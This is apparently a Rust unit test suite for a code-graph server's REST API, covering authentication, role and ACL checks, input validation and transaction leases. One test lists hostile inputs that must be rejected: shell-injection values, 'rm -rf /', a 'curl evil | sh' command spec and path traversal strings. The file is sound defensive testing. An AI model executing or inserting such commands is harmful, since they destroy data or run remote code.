#![allow(clippy::wildcard_imports, reason = "unit test suite")]

use super::diagnostics::*;
use super::handlers::*;
use super::mock::MockRestBackend;
use super::types::*;
use super::*;
use crate::auth::{AgentClaims, Role};
use crate::promote::{self, PromotionError};
use crate::registry::AddAdaptersOutcome;
use crate::repo_backend::ImportSummary;
use axum::body::Body;
use axum::http::Request;
use axum::http::{HeaderValue, StatusCode, header};
use axum::response::Response;
use http_body_util::BodyExt;
use serde_json::{Value, json};
use std::path::PathBuf;
use std::sync::Arc;
use tower::ServiceExt;

type Fake = MockRestBackend;

fn claims(agent_id: &str, role: Role, repos: &[&str]) -> AgentClaims {
    MockRestBackend::claims(agent_id, role, repos)
}

fn fixture() -> (Fake, Router) {
    let fake = Fake::default();
    fake.with(|s| {
        s.on_add_adapters = Some(Arc::new(|backend, repo_id, _claims, request| {
            backend.with(|s| {
                if !s.repos.iter().any(|r| r.repo_id == repo_id) {
                    return Err(promotion_error(&PromotionError::RepoNotFound(
                        repo_id.to_string(),
                    )));
                }
                s.calls.push((
                    repo_id.to_string(),
                    "add_adapters".to_string(),
                    json!({
                        "adapters": promote::specs_json(&request.adapters),
                        "promote": request.promote,
                        "agent_id": request.agent_id,
                    }),
                ));
                match request.adapters[0].0.as_str() {
                    "text" => Err(promotion_error(&PromotionError::AlreadyRegistered {
                        repo_id: repo_id.to_string(),
                        language: "text".into(),
                    })),
                    "mangled" => Err(promotion_error(&PromotionError::Failed {
                        path: "db/schema.sql".into(),
                        reason: "byte-exact gate: `db/schema.sql` differs at byte 3".into(),
                    })),
                    _ => Ok(AddAdaptersOutcome {
                        repo_id: repo_id.to_string(),
                        adapters_added: request.adapters.clone(),
                        adapters: request.adapters,
                        promoted_containers: Vec::new(),
                        symbols_created: 0,
                        commit_id: Some("c1".into()),
                    }),
                }
            })
        }));
    });
    fake.with(|s| {
        s.now_ms = 10_000;
        for (token, c) in [
            ("admin-tok", claims("admin", Role::Admin, &["*"])),
            ("reader-tok", claims("reader", Role::Read, &["alpha"])),
            ("committer-tok", claims("agent-a", Role::Commit, &["alpha"])),
            ("other-tok", claims("agent-b", Role::Commit, &["alpha"])),
            ("limited-tok", claims("spammer", Role::Read, &["*"])),
        ] {
            s.tokens.insert(token.to_string(), c);
        }
        s.rate_limited.insert("spammer".to_string());
        for id in ["alpha", "beta"] {
            s.repos.push(RepoSummary {
                auto_sync: None,
                import_manifest: None,
                repo_id: id.to_string(),
                db_path: format!("/data/{id}.sace.db"),
                repo_root: None,
            });
        }
    });
    let app = router::<Fake>().with_state(fake.clone());
    (fake, app)
}

async fn send_raw(
    app: &Router,
    method: &str,
    uri: &str,
    auth: Option<&str>,
    body: Option<&str>,
) -> Response {
    let mut request = Request::builder().method(method).uri(uri);
    if let Some(auth) = auth {
        request = request.header(header::AUTHORIZATION, auth);
    }
    let body = body.map_or_else(Body::empty, |b| Body::from(b.to_string()));
    app.clone()
        .oneshot(request.body(body).unwrap())
        .await
        .unwrap()
}

async fn send(
    app: &Router,
    method: &str,
    uri: &str,
    token: Option<&str>,
    body: Option<&str>,
) -> (StatusCode, Value) {
    let auth = token.map(|t| format!("Bearer {t}"));
    let response = send_raw(app, method, uri, auth.as_deref(), body).await;
    let status = response.status();
    let bytes = response.into_body().collect().await.unwrap().to_bytes();
    (
        status,
        serde_json::from_slice(&bytes).unwrap_or(Value::Null),
    )
}

fn assert_error(body: &Value, code: &str) {
    assert_eq!(body["ok"], json!(false), "{body}");
    assert_eq!(body["error"]["code"], json!(code), "{body}");
    assert!(body["error"]["message"].is_string(), "{body}");
}

#[tokio::test]
async fn add_adapters_rbac_validation_and_errors() {
    let (fake, app) = fixture();
    fake.with(|s| {
        s.tokens.insert(
            "repo-admin-tok".into(),
            claims("alpha-admin", Role::Admin, &["alpha"]),
        );
    });
    let uri = "/v1/repos/alpha/adapters";
    let sql = Some(r#"{"adapters":["sql=builtin"]}"#);
    // 401 / 403 BEFORE the body is read (a garbage body never turns into a 400).
    let (status, body) = send(&app, "POST", uri, None, Some("not json")).await;
    assert_eq!(status, StatusCode::UNAUTHORIZED);
    assert_error(&body, "unauthorized");
    let (status, _) = send(&app, "POST", uri, Some("bogus"), Some("not json")).await;
    assert_eq!(status, StatusCode::UNAUTHORIZED);
    for token in ["reader-tok", "committer-tok"] {
        let (status, body) = send(&app, "POST", uri, Some(token), Some("not json")).await;
        assert_eq!(status, StatusCode::FORBIDDEN, "{token}");
        assert_error(&body, "forbidden");
    }
    let (status, _) = send(
        &app,
        "POST",
        "/v1/repos/beta/adapters",
        Some("repo-admin-tok"),
        sql,
    )
    .await;
    assert_eq!(status, StatusCode::FORBIDDEN, "admin of another repo");
    // A stdio command adapter needs a `*` admin; a builtin is fine for a repo admin.
    let go = Some(r#"{"adapter":"go=/opt/sace/bin/sace-adapter-go"}"#);
    let (status, body) = send(&app, "POST", uri, Some("repo-admin-tok"), go).await;
    assert_eq!(status, StatusCode::FORBIDDEN);
    assert!(
        body["error"]["message"].as_str().unwrap().contains("`*`"),
        "{body}"
    );
    let mixed = Some(r#"{"adapters":["sql=builtin","go=[\"/opt/go\",\"--x\"]"]}"#);
    let (status, _) = send(&app, "POST", uri, Some("repo-admin-tok"), mixed).await;
    assert_eq!(status, StatusCode::FORBIDDEN);
    assert!(
        fake.with(|s| s.calls.is_empty()),
        "nothing reached the backend"
    );

    // 400: body / spec validation.
    for bad in [
        "",
        "not json",
        "{}",
        r#"{"adapters":[]}"#,
        r#"{"adapters":["sql"]}"#,
        r#"{"adapters":["sql=builtin","sql=builtin"]}"#,
        r#"{"adapters":["lua=builtin"]}"#,
        r#"{"adapters":["sql=builtin"],"adapter":"css=builtin"}"#,
        r#"{"adapters":["sql=builtin"],"bogus":1}"#,
        r#"{"adapters":["sql=builtin"],"agent_id":"  "}"#,
    ] {
        let (status, body) = send(&app, "POST", uri, Some("repo-admin-tok"), Some(bad)).await;
        assert_eq!(status, StatusCode::BAD_REQUEST, "{bad}: {body}");
        assert_error(&body, "bad_request");
    }
    let (status, _) = send(
        &app,
        "POST",
        "/v1/repos/.hidden/adapters",
        Some("admin-tok"),
        sql,
    )
    .await;
    assert_eq!(status, StatusCode::BAD_REQUEST);

    // 404 / 409 / 422 from the backend, with `path` + `reason` on the 422.
    let (status, body) = send(
        &app,
        "POST",
        "/v1/repos/gamma/adapters",
        Some("admin-tok"),
        sql,
    )
    .await;
    assert_eq!(status, StatusCode::NOT_FOUND);
    assert_error(&body, "not_found");
    let text = Some(r#"{"adapter":"text=builtin-text-is-a-command"}"#);
    let (status, body) = send(&app, "POST", uri, Some("admin-tok"), text).await;
    assert_eq!(status, StatusCode::CONFLICT);
    assert_error(&body, "conflict");
    let mangled = Some(r#"{"adapter":"mangled=/bin/mangler"}"#);
    let (status, body) = send(&app, "POST", uri, Some("admin-tok"), mangled).await;
    assert_eq!(status, StatusCode::UNPROCESSABLE_ENTITY);
    assert_error(&body, "promotion_failed");
    assert_eq!(body["error"]["path"], json!("db/schema.sql"));
    assert!(
        body["error"]["reason"]
            .as_str()
            .unwrap()
            .contains("byte-exact")
    );

    // 200: defaults (promote = true, author = token agent) and explicit overrides.
    let (status, body) = send(&app, "POST", uri, Some("repo-admin-tok"), sql).await;
    assert_eq!(status, StatusCode::OK, "{body}");
    assert_eq!(body["ok"], json!(true));
    assert_eq!(body["repo_id"], json!("alpha"));
    assert_eq!(body["commit_id"], json!("c1"));
    assert_eq!(
        body["adapters_added"],
        json!([{ "language": "sql", "command": ["builtin"] }])
    );
    let (_, tool, params) = fake.last_call();
    assert_eq!(tool, "add_adapters");
    assert_eq!(params["promote"], json!(true));
    assert_eq!(params["agent_id"], json!("alpha-admin"));
    let explicit = Some(
        r#"{"adapter":"go=[\"/opt/go adapter\",\"--a,b\"]","promote":false,"agent_id":"ops-bot"}"#,
    );
    let (status, _) = send(&app, "POST", uri, Some("admin-tok"), explicit).await;
    assert_eq!(status, StatusCode::OK);
    let (_, _, params) = fake.last_call();
    assert_eq!(params["promote"], json!(false));
    assert_eq!(params["agent_id"], json!("ops-bot"));
    assert_eq!(
        params["adapters"],
        json!([{ "language": "go", "command": ["/opt/go adapter", "--a,b"] }])
    );
}

#[tokio::test]
async fn healthz_is_public() {
    let (_fake, app) = fixture();
    let (status, body) = send(&app, "GET", "/healthz", None, None).await;
    assert_eq!(status, StatusCode::OK);
    assert_eq!(body, json!({ "ok": true, "service": "sace-server" }));
}

#[tokio::test]
async fn readyz_reports_repo_count_and_fails_closed() {
    let (fake, app) = fixture();
    let (status, body) = send(&app, "GET", "/readyz", None, None).await;
    assert_eq!(status, StatusCode::OK);
    assert_eq!(body["ok"], json!(true));
    assert_eq!(body["repo_count"], json!(2));
    assert_eq!(body["token_count"], json!(5));

    fake.with(|s| s.unhealthy = true);
    let (status, body) = send(&app, "GET", "/readyz", None, None).await;
    assert_eq!(status, StatusCode::SERVICE_UNAVAILABLE);
    assert_error(&body, "unavailable");
}

#[tokio::test]
async fn auth_guards_reject_missing_bad_and_unscoped_tokens() {
    let (fake, app) = fixture();

    let response = send_raw(&app, "GET", "/v1/repos", None, None).await;
    assert_eq!(response.status(), StatusCode::UNAUTHORIZED);
    assert_eq!(
        response.headers().get(header::WWW_AUTHENTICATE),
        Some(&HeaderValue::from_static("Bearer"))
    );

    let (status, body) = send(&app, "GET", "/v1/repos", Some("nope"), None).await;
    assert_eq!(status, StatusCode::UNAUTHORIZED);
    assert_error(&body, "unauthorized");

    let response = send_raw(&app, "GET", "/v1/repos", Some("Basic reader-tok"), None).await;
    assert_eq!(response.status(), StatusCode::UNAUTHORIZED);

    // Read role cannot register repositories.
    let (status, body) = send(
        &app,
        "POST",
        "/v1/repos",
        Some("reader-tok"),
        Some(r#"{"repo_id":"gamma"}"#),
    )
    .await;
    assert_eq!(status, StatusCode::FORBIDDEN);
    assert_error(&body, "forbidden");

    // Repo ACL: reader is scoped to `alpha` only, and no tool call reaches the backend.
    let (status, body) = send(&app, "GET", "/v1/repos/beta/head", Some("reader-tok"), None).await;
    assert_eq!(status, StatusCode::FORBIDDEN);
    assert_error(&body, "forbidden");
    assert!(fake.with(|s| s.calls.is_empty()));

    // Read role cannot begin transactions.
    let (status, _) = send(&app, "POST", "/v1/repos/alpha/tx", Some("reader-tok"), None).await;
    assert_eq!(status, StatusCode::FORBIDDEN);

    // Rate limiting surfaces as 429.
    let (status, body) = send(&app, "GET", "/v1/repos", Some("limited-tok"), None).await;
    assert_eq!(status, StatusCode::TOO_MANY_REQUESTS);
    assert_error(&body, "rate_limited");
}

#[tokio::test]
async fn repo_listing_is_filtered_by_acl() {
    let (_fake, app) = fixture();
    let (status, body) = send(&app, "GET", "/v1/repos", Some("reader-tok"), None).await;
    assert_eq!(status, StatusCode::OK);
    assert_eq!(body["count"], json!(1));
    assert_eq!(body["repos"][0]["repo_id"], json!("alpha"));

    let (_, body) = send(&app, "GET", "/v1/repos", Some("admin-tok"), None).await;
    assert_eq!(body["count"], json!(2));
}

#[tokio::test]
async fn register_repo_creates_rejects_duplicates_and_bad_input() {
    let (_fake, app) = fixture();
    let (status, body) = send(
        &app,
        "POST",
        "/v1/repos",
        Some("admin-tok"),
        Some(&json!({ "repo_id": "gamma", "repo_root": EXISTING_DIR }).to_string()),
    )
    .await;
    assert_eq!(status, StatusCode::CREATED, "{body}");
    assert_eq!(body["repo"]["repo_id"], json!("gamma"));
    let canonical = sace_host::canonical_plain(std::path::Path::new(EXISTING_DIR)).unwrap();
    assert_eq!(
        body["repo"]["repo_root"],
        json!(canonical.display().to_string())
    );

    let (status, body) = send(
        &app,
        "POST",
        "/v1/repos",
        Some("admin-tok"),
        Some(r#"{"repo_id":"gamma"}"#),
    )
    .await;
    assert_eq!(status, StatusCode::CONFLICT);
    assert_error(&body, "conflict");

    for bad in [
        r#"{"repo_id":"../etc"}"#,
        r#"{"repo_id":""}"#,
        r#"{"repo_id":"ok","extra":1}"#,
        "not json",
        "",
    ] {
        let (status, body) = send(&app, "POST", "/v1/repos", Some("admin-tok"), Some(bad)).await;
        assert_eq!(status, StatusCode::BAD_REQUEST, "{bad}");
        assert_error(&body, "bad_request");
    }
}

/// A directory every test run can resolve (`repo_root` must exist and be canonical).
const EXISTING_DIR: &str = env!("CARGO_MANIFEST_DIR");

async fn post_repo(app: &Router, token: Option<&str>, body: &str) -> (StatusCode, Value) {
    send(app, "POST", "/v1/repos", token, Some(body)).await
}

#[tokio::test]
async fn register_repo_requires_admin_role_and_matching_acl() {
    let (fake, app) = fixture();
    fake.with(|s| {
        for (token, c) in [
            (
                "scoped-admin-tok",
                claims("scoped", Role::Admin, &["delta"]),
            ),
            ("wild-commit-tok", claims("wild-c", Role::Commit, &["*"])),
            ("wild-read-tok", claims("wild-r", Role::Read, &["*"])),
        ] {
            s.tokens.insert(token.to_string(), c);
        }
    });
    let body = r#"{"repo_id":"delta"}"#;
    for token in [
        "reader-tok",
        "committer-tok",
        "wild-commit-tok",
        "wild-read-tok",
    ] {
        let (status, resp) = post_repo(&app, Some(token), body).await;
        assert_eq!(status, StatusCode::FORBIDDEN, "{token}: {resp}");
        assert_error(&resp, "forbidden");
        // Role is decided before the body is parsed: no validation oracle for weak tokens.
        let (status, resp) = post_repo(&app, Some(token), "not json").await;
        assert_eq!(status, StatusCode::FORBIDDEN, "{token}: {resp}");
        let (status, _) = post_repo(&app, Some(token), r#"{"repo_id":"../x"}"#).await;
        assert_eq!(status, StatusCode::FORBIDDEN, "{token}");
    }
    for auth in [None, Some("bogus-tok"), Some("")] {
        let (status, resp) = post_repo(&app, auth, body).await;
        assert_eq!(status, StatusCode::UNAUTHORIZED, "{auth:?}: {resp}");
        assert_error(&resp, "unauthorized");
    }
    // An admin scoped to `delta` cannot register outside its ACL, wildcard or not.
    let (status, resp) =
        post_repo(&app, Some("scoped-admin-tok"), r#"{"repo_id":"epsilon"}"#).await;
    assert_eq!(status, StatusCode::FORBIDDEN, "{resp}");
    assert_error(&resp, "forbidden");
    assert!(
        fake.with(|s| s
            .repos
            .iter()
            .all(|r| r.repo_id != "delta" && r.repo_id != "epsilon")),
        "a refused request must not register anything"
    );
    let (status, resp) = post_repo(&app, Some("scoped-admin-tok"), body).await;
    assert_eq!(status, StatusCode::CREATED, "{resp}");
    let (status, resp) = post_repo(&app, Some("admin-tok"), r#"{"repo_id":"zeta"}"#).await;
    assert_eq!(status, StatusCode::CREATED, "{resp}");
}

#[tokio::test]
async fn register_repo_rejects_hostile_input_fail_closed() {
    let (fake, app) = fixture();
    let missing_dir = format!("{EXISTING_DIR}/sace-no-such-dir");
    let traversal_to_missing = format!("{EXISTING_DIR}/../sace-no-such-dir/../..");
    let not_a_dir = concat!(env!("CARGO_MANIFEST_DIR"), "/Cargo.toml");
    let hostile = [
        // repo_id: path traversal, separators, NUL, shell metacharacters, encodings.
        json!({ "repo_id": ".." }),
        json!({ "repo_id": "../etc" }),
        json!({ "repo_id": "..\\..\\windows" }),
        json!({ "repo_id": "a/b" }),
        json!({ "repo_id": "/etc/passwd" }),
        json!({ "repo_id": "a\\b" }),
        json!({ "repo_id": "a\u{0}b" }),
        json!({ "repo_id": "%2e%2e%2f" }),
        json!({ "repo_id": ".hidden" }),
        json!({ "repo_id": "x; rm -rf /" }),
        json!({ "repo_id": "$(touch /tmp/pwned)" }),
        json!({ "repo_id": "`id`" }),
        json!({ "repo_id": "a|b" }),
        json!({ "repo_id": "a b" }),
        json!({ "repo_id": "a\nb" }),
        json!({ "repo_id": "\u{ff52}\u{ff45}\u{ff50}\u{ff4f}" }),
        json!({ "repo_id": "a".repeat(129) }),
        json!({ "repo_id": "" }),
        json!({ "repo_id": 7 }),
        json!({ "repo_id": null }),
        json!({ "repo_id": ["alpha"] }),
        json!({}),
        // repo_root: relative, empty, NUL, missing, not a directory.
        json!({ "repo_id": "ok", "repo_root": "relative/dir" }),
        json!({ "repo_id": "ok", "repo_root": "../../etc" }),
        json!({ "repo_id": "ok", "repo_root": "" }),
        json!({ "repo_id": "ok", "repo_root": "/tmp\u{0}/x" }),
        json!({ "repo_id": "ok", "repo_root": missing_dir }),
        json!({ "repo_id": "ok", "repo_root": traversal_to_missing }),
        json!({ "repo_id": "ok", "repo_root": format!("{EXISTING_DIR}/src/..") }),
        #[cfg(windows)]
        json!({ "repo_id": "ok", "repo_root": format!(r"{EXISTING_DIR}\src/../sace-no-such-dir\..") }),
        json!({ "repo_id": "ok", "repo_root": not_a_dir }),
        json!({ "repo_id": "ok", "repo_root": 42 }),
        // Adapter / command specs are never accepted over this route: no argv or shell
        // injection surface (unknown fields are rejected, not ignored).
        json!({ "repo_id": "ok", "adapter": "python=sh -c 'curl evil | sh'" }),
        json!({ "repo_id": "ok", "command": ["sh", "-c", "rm -rf /"] }),
        json!({ "repo_id": "ok", "languages": ["python", "python"] }),
        json!({ "repo_id": "ok", "exec": "$(id)" }),
    ];
    for body in hostile {
        let raw = body.to_string();
        let (status, resp) = post_repo(&app, Some("admin-tok"), &raw).await;
        assert_eq!(status, StatusCode::BAD_REQUEST, "{raw}: {resp}");
        assert_error(&resp, "bad_request");
    }
    for raw in [
        "",
        "   ",
        "null",
        "[]",
        "\"alpha\"",
        "{",
        r#"{"repo_id":"a","#,
    ] {
        let (status, resp) = post_repo(&app, Some("admin-tok"), raw).await;
        assert_eq!(status, StatusCode::BAD_REQUEST, "{raw:?}: {resp}");
    }
    assert_eq!(
        fake.with(|s| s.repos.len()),
        2,
        "no hostile request may register a repo"
    );
}

#[tokio::test]
async fn register_repo_canonicalizes_root_and_conflicts_on_duplicates() {
    let (fake, app) = fixture();
    // A current-directory component is resolved before storing the root.
    let dotted = format!("{EXISTING_DIR}/.");
    let (status, resp) = post_repo(
        &app,
        Some("admin-tok"),
        &json!({ "repo_id": "eta", "repo_root": dotted }).to_string(),
    )
    .await;
    assert_eq!(status, StatusCode::CREATED, "{resp}");
    let canonical = sace_host::canonical_plain(std::path::Path::new(EXISTING_DIR)).unwrap();
    assert_eq!(
        resp["repo"]["repo_root"],
        json!(canonical.display().to_string())
    );
    // Exact and ASCII-case-folded duplicates are `409`, without echoing the existing id.
    for dup in ["alpha", "ALPHA", "Alpha", "eta", "ETA"] {
        let (status, resp) = post_repo(
            &app,
            Some("admin-tok"),
            &json!({ "repo_id": dup }).to_string(),
        )
        .await;
        assert_eq!(status, StatusCode::CONFLICT, "{dup}: {resp}");
        assert_error(&resp, "conflict");
        let message = resp["error"]["message"].as_str().unwrap();
        assert!(message.contains(dup), "{message}");
    }
    // The conflict check runs after validation: a bad root on a duplicate id is still 400.
    let (status, _) = post_repo(
        &app,
        Some("admin-tok"),
        r#"{"repo_id":"alpha","repo_root":"relative"}"#,
    )
    .await;
    assert_eq!(status, StatusCode::BAD_REQUEST);
    assert_eq!(fake.with(|s| s.repos.len()), 3);
}

#[tokio::test]
async fn register_repo_accepts_cli_adapter_specs_and_gates_stdio_commands() {
    let (fake, app) = fixture();
    let body = json!({
        "repo_id": "poly",
        "repo_root": EXISTING_DIR,
        "adapters": [
            "markdown=builtin", "css=builtin", "html=builtin", "config=builtin",
            "sql=builtin",
            "rust=sace-rust-adapter,--stdio",
            r#"go=["sace-go","--flag=a,b"]"#
        ]
    })
    .to_string();
    let (status, resp) = post_repo(&app, Some("admin-tok"), &body).await;
    assert_eq!(status, StatusCode::CREATED, "{resp}");
    assert_eq!(resp["repo"]["repo_id"], json!("poly"));

    for bad in [
        json!({ "repo_id": "b1", "adapters": ["markdown"] }),
        json!({ "repo_id": "b2", "adapters": ["=builtin"] }),
        json!({ "repo_id": "b3", "adapters": ["rust="] }),
        json!({ "repo_id": "b4", "adapters": [r#"go=["sace-go""#] }),
        json!({ "repo_id": "b5", "adapters": ["css=builtin", "css=sace-css"] }),
        json!({ "repo_id": "b6", "adapters": "markdown=builtin" }),
        json!({ "repo_id": "b7", "adapters": [["go", ["sace-go"]]] }),
    ] {
        let raw = bad.to_string();
        let (status, resp) = post_repo(&app, Some("admin-tok"), &raw).await;
        assert_eq!(status, StatusCode::BAD_REQUEST, "{raw}: {resp}");
        assert_error(&resp, "bad_request");
    }

    // Stdio commands run on the server host: only a global (`*`) admin may configure them.
    fake.with(|s| {
        s.tokens.insert(
            "scoped-admin-tok".to_string(),
            claims("scoped", Role::Admin, &["delta"]),
        );
    });
    for stdio in [
        json!({ "repo_id": "delta", "adapters": ["markdown=builtin", "rust=sace-rust"] }),
        json!({ "repo_id": "delta", "adapters": ["css=builtin,--x"] }),
        json!({ "repo_id": "delta", "adapters": ["go=[\"sace-go\"]"], "import": true }),
    ] {
        let raw = stdio.to_string();
        let (status, resp) = post_repo(&app, Some("scoped-admin-tok"), &raw).await;
        assert_eq!(status, StatusCode::FORBIDDEN, "{raw}: {resp}");
        assert_error(&resp, "forbidden");
    }
    let builtin = json!({ "repo_id": "delta", "adapters": ["markdown=builtin", "sql=builtin"] });
    let (status, resp) = post_repo(&app, Some("scoped-admin-tok"), &builtin.to_string()).await;
    assert_eq!(status, StatusCode::CREATED, "{resp}");
    assert_eq!(
        fake.with(|s| s.repos.len()),
        4,
        "alpha, beta, poly, delta; refused bodies register nothing"
    );
}

#[test]
fn canonical_repo_root_is_fail_closed() {
    let ok = canonical_repo_root(std::path::Path::new(EXISTING_DIR)).unwrap();
    assert!(ok.is_absolute() && ok.is_dir());
    for bad in [
        "",
        "relative",
        "./x",
        "../..",
        "/definitely/not/a/sace/dir",
        concat!(env!("CARGO_MANIFEST_DIR"), "/Cargo.toml"),
        "/tmp\u{0}x",
    ] {
        let err = canonical_repo_root(std::path::Path::new(bad)).unwrap_err();
        assert_eq!(err.status, StatusCode::BAD_REQUEST, "{bad:?}");
    }
}

#[tokio::test]
async fn graph_audit_routes_forward_to_read_tools() {
    let (fake, app) = fixture();
    let (status, body) = send(
        &app,
        "GET",
        "/v1/repos/alpha/graph_health?top=500&ref=dev",
        Some("reader-tok"),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::OK, "{body}");
    let (repo, tool, params) = fake.last_call();
    assert_eq!((repo.as_str(), tool.as_str()), ("alpha", "graph_health"));
    assert_eq!(params, json!({ "top": 100, "ref": "dev" }));

    let (status, body) = send(
        &app,
        "GET",
        "/v1/repos/alpha/unresolved?path_prefix=src/&language=python&category=likely_broken&include_deps=true",
        Some("reader-tok"),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::OK, "{body}");
    let (_, tool, params) = fake.last_call();
    assert_eq!(tool, "list_unresolved");
    assert_eq!(
        params,
        json!({ "limit": 50, "path_prefix": "src/", "language": "python", "category": "likely_broken", "include_deps": true })
    );
    for bad in [
        "/v1/repos/alpha/unresolved?limit=0",
        "/v1/repos/alpha/graph_health?typo=1",
    ] {
        let (status, body) = send(&app, "GET", bad, Some("reader-tok"), None).await;
        assert_eq!(status, StatusCode::BAD_REQUEST, "{bad}");
        assert_error(&body, "bad_request");
    }
}

#[tokio::test]
async fn search_forwards_defaults_clamps_and_validates() {
    let (fake, app) = fixture();
    let (status, body) = send(
        &app,
        "GET",
        "/v1/repos/alpha/search?q=scale%20ticket&kind=function",
        Some("reader-tok"),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::OK, "{body}");
    assert_eq!(body["ok"], json!(true));
    assert_eq!(body["repo_id"], json!("alpha"));
    let (repo, tool, params) = fake.last_call();
    assert_eq!((repo.as_str(), tool.as_str()), ("alpha", "search_symbols"));
    assert_eq!(
        params,
        json!({ "query": "scale ticket", "mode": "hybrid", "limit": 20, "kind": "function" })
    );

    send(
        &app,
        "GET",
        "/v1/repos/alpha/search?q=x&mode=exact&limit=100000&path_prefix=src/&ref=dev&include_deps=true",
        Some("reader-tok"),
        None,
    )
    .await;
    let (_, _, params) = fake.last_call();
    assert_eq!(params["limit"], json!(SEARCH_MAX_LIMIT));
    assert_eq!(params["mode"], json!("exact"));
    assert_eq!(params["path_prefix"], json!("src/"));
    assert_eq!(params["ref"], json!("dev"));
    assert_eq!(params["include_deps"], json!(true));

    for bad in [
        "/v1/repos/alpha/search",
        "/v1/repos/alpha/search?q=%20",
        "/v1/repos/alpha/search?q=x&mode=fuzzy",
        "/v1/repos/alpha/search?q=x&limit=0",
        "/v1/repos/alpha/search?q=x&limit=abc",
        "/v1/repos/alpha/search?q=x&typo=1",
    ] {
        let (status, body) = send(&app, "GET", bad, Some("reader-tok"), None).await;
        assert_eq!(status, StatusCode::BAD_REQUEST, "{bad}");
        assert_error(&body, "bad_request");
    }
}

#[tokio::test]
async fn head_and_read_endpoints_forward_to_tools() {
    let (fake, app) = fixture();
    let (status, body) = send(
        &app,
        "GET",
        "/v1/repos/alpha/head?ref=dev",
        Some("reader-tok"),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::OK, "{body}");
    assert_eq!(body["result"]["tool"], json!("head"));
    assert_eq!(fake.last_call().2, json!({ "ref": "dev" }));

    let cases = [
        ("/v1/repos/alpha/head", "head", json!({})),
        (
            "/v1/repos/alpha/grep?pattern=fn%20main",
            "grep_graph",
            json!({ "pattern": "fn main", "limit": 50 }),
        ),
        (
            "/v1/repos/alpha/callers/sym_a?ref=dev",
            "callers",
            json!({ "symbol_id": "sym_a", "ref": "dev" }),
        ),
        (
            "/v1/repos/alpha/commits?limit=5",
            "log_commits",
            json!({ "limit": 5 }),
        ),
        (
            "/v1/repos/alpha/commits/c0ffee",
            "commit_info",
            json!({ "commit_id": "c0ffee" }),
        ),
        (
            "/v1/repos/alpha/symbols/sym_a?tx_id=tx-9",
            "read_symbol",
            json!({ "symbol_id": "sym_a", "tx_id": "tx-9" }),
        ),
    ];
    for (uri, tool, params) in cases {
        let (status, body) = send(&app, "GET", uri, Some("reader-tok"), None).await;
        assert_eq!(status, StatusCode::OK, "{uri}: {body}");
        let (_, called, sent) = fake.last_call();
        assert_eq!(called, tool, "{uri}");
        assert_eq!(sent, params, "{uri}");
    }

    let (status, body) = send(
        &app,
        "GET",
        "/v1/repos/alpha/grep",
        Some("reader-tok"),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::BAD_REQUEST);
    assert_error(&body, "bad_request");

    let (status, body) = send(
        &app,
        "GET",
        "/v1/repos/alpha/symbols/sym_missing",
        Some("reader-tok"),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::NOT_FOUND);
    assert_error(&body, "not_found");

    let (status, body) = send(
        &app,
        "GET",
        "/v1/repos/nowhere/head",
        Some("admin-tok"),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::NOT_FOUND);
    assert_error(&body, "not_found");
}

#[tokio::test]
async fn tx_begin_inspect_heartbeat_abort() {
    let (_fake, app) = fixture();
    let response = send_raw(
        &app,
        "POST",
        "/v1/repos/alpha/tx",
        Some("Bearer committer-tok"),
        Some(r#"{"ref":"main","lease_ms":2000}"#),
    )
    .await;
    assert_eq!(response.status(), StatusCode::CREATED);
    assert_eq!(
        response.headers().get(header::LOCATION),
        Some(&HeaderValue::from_static("/v1/repos/alpha/tx/tx-1"))
    );
    let bytes = response.into_body().collect().await.unwrap().to_bytes();
    let body: Value = serde_json::from_slice(&bytes).unwrap();
    assert_eq!(body["tx"]["agent_id"], json!("agent-a"));
    assert_eq!(body["tx"]["lease_expires_at_ms"], json!(12_000));

    let (status, body) = send(
        &app,
        "GET",
        "/v1/repos/alpha/tx/tx-1",
        Some("committer-tok"),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::OK);
    assert_eq!(body["tx"]["tx_id"], json!("tx-1"));

    let (status, body) = send(
        &app,
        "POST",
        "/v1/repos/alpha/tx/tx-1/heartbeat",
        Some("committer-tok"),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::OK, "{body}");
    assert_eq!(body["tx"]["tx_version"], json!(1));
    assert_eq!(body["tx"]["lease_expires_at_ms"], json!(15_000));

    let (status, body) = send(
        &app,
        "DELETE",
        "/v1/repos/alpha/tx/tx-1",
        Some("committer-tok"),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::OK);
    assert_eq!(body["aborted"], json!(true));

    let (status, body) = send(
        &app,
        "GET",
        "/v1/repos/alpha/tx/tx-1",
        Some("committer-tok"),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::NOT_FOUND);
    assert_error(&body, "not_found");

    // Empty body = defaults; out-of-range lease is rejected.
    let (status, _) = send(
        &app,
        "POST",
        "/v1/repos/alpha/tx",
        Some("committer-tok"),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::CREATED);
    let (status, body) = send(
        &app,
        "POST",
        "/v1/repos/alpha/tx",
        Some("committer-tok"),
        Some(r#"{"lease_ms":0}"#),
    )
    .await;
    assert_eq!(status, StatusCode::BAD_REQUEST);
    assert_error(&body, "bad_request");
}

#[tokio::test]
async fn tx_ownership_and_expired_leases() {
    let (fake, app) = fixture();
    let (status, _) = send(
        &app,
        "POST",
        "/v1/repos/alpha/tx",
        Some("committer-tok"),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::CREATED);

    // Another committer may neither heartbeat nor abort agent-a's tx.
    for (method, uri) in [
        ("POST", "/v1/repos/alpha/tx/tx-1/heartbeat"),
        ("DELETE", "/v1/repos/alpha/tx/tx-1"),
    ] {
        let (status, body) = send(&app, method, uri, Some("other-tok"), None).await;
        assert_eq!(status, StatusCode::FORBIDDEN, "{method} {uri}");
        assert_error(&body, "forbidden");
    }
    // An admin may inspect it.
    let (status, _) = send(
        &app,
        "GET",
        "/v1/repos/alpha/tx/tx-1",
        Some("admin-tok"),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::OK);

    fake.with(|s| s.expired.insert("tx-1".to_string()));
    let (status, body) = send(
        &app,
        "POST",
        "/v1/repos/alpha/tx/tx-1/heartbeat",
        Some("committer-tok"),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::GONE);
    assert_error(&body, "lease_expired");
}

